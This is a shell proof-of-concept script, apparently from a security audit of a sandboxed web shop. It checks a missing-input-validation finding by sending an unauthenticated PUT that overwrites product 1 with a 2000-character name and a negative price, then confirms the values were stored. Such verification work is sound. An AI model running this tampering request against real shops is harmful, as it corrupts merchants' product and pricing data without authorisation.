#!/bin/sh
# G23 / A05 (+A06): no input validation layer. The Product model declares no validators at
# all (models/product.ts:15-25) and the User model only constrains role with isIn
# (models/user.ts:27-31). Nothing enforces presence, type, length or range on product fields.
#
# This PoC updates a seeded product with structurally abusive values that any validation
# layer would reject — a multi-kilobyte name and a negative price — through the unauthenticated
# PUT /api/Products/:id handler, and shows the server stores them verbatim (2xx, no 400).
#
# exit 0 = abusive values accepted and persisted unchanged (no validation)
# exit 3 = server rejected the invalid input (validation present)
# exit 2 = preparation failure
# other  = broken
set -u
BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"
command -v curl >/dev/null 2>&1 || { echo "prep: curl missing"; exit 2; }
command -v jq   >/dev/null 2>&1 || { echo "prep: jq missing"; exit 2; }

# Confirm target product exists.
pre=$(curl -s "$BASE/api/Products") || { echo "prep: list curl failed"; exit 2; }
have=$(printf '%s' "$pre" | jq -r '[.data[] | select(.id==1)] | length' 2>/dev/null)
[ "$have" = "1" ] || { echo "prep: seeded product id 1 not found: $pre"; exit 2; }

# Build a 2000-char name — a validated model would cap length.
LONGNAME=$(awk 'BEGIN{while(i++<2000)printf "A"}')
body=$(jq -n --arg n "$LONGNAME" '{name:$n, description:"g23", price:-99999.99}')

code=$(curl -s -o /tmp/g23.out -w '%{http_code}' -X PUT "$BASE/api/Products/1" \
  -H 'Content-Type: application/json' --data "$body") \
  || { echo "prep: put curl failed"; exit 2; }

echo "REQUEST  PUT $BASE/api/Products/1  (name=2000x'A', price=-99999.99)"
echo "RESPONSE HTTP $code"

# Re-read persisted state.
post=$(curl -s "$BASE/api/Products") || { echo "prep: reread curl failed"; exit 2; }
stored_len=$(printf '%s' "$post" | jq -r '(.data[] | select(.id==1) | .name) | length' 2>/dev/null)
stored_price=$(printf '%s' "$post" | jq -r '.data[] | select(.id==1) | .price' 2>/dev/null)
echo "PERSISTED name length=$stored_len  price=$stored_price"

case "$code" in
  2??)
    if [ "$stored_len" = "2000" ] && printf '%s' "$stored_price" | grep -q '^-'; then
      echo "VULNERABLE: 2000-char name and negative price accepted and stored verbatim — no length/range/type validation (Product model has no validators, models/product.ts:15-25)."
      exit 0
    fi
    echo "accepted (HTTP $code) but persisted values not as expected (len=$stored_len price=$stored_price)"
    exit 1
    ;;
  400)
    echo "defense held: input validation rejected the request (HTTP 400)"
    exit 3
    ;;
  *)
    echo "unexpected HTTP $code (body: $(cat /tmp/g23.out 2>/dev/null | head -c 200))"
    exit 1
    ;;
esac
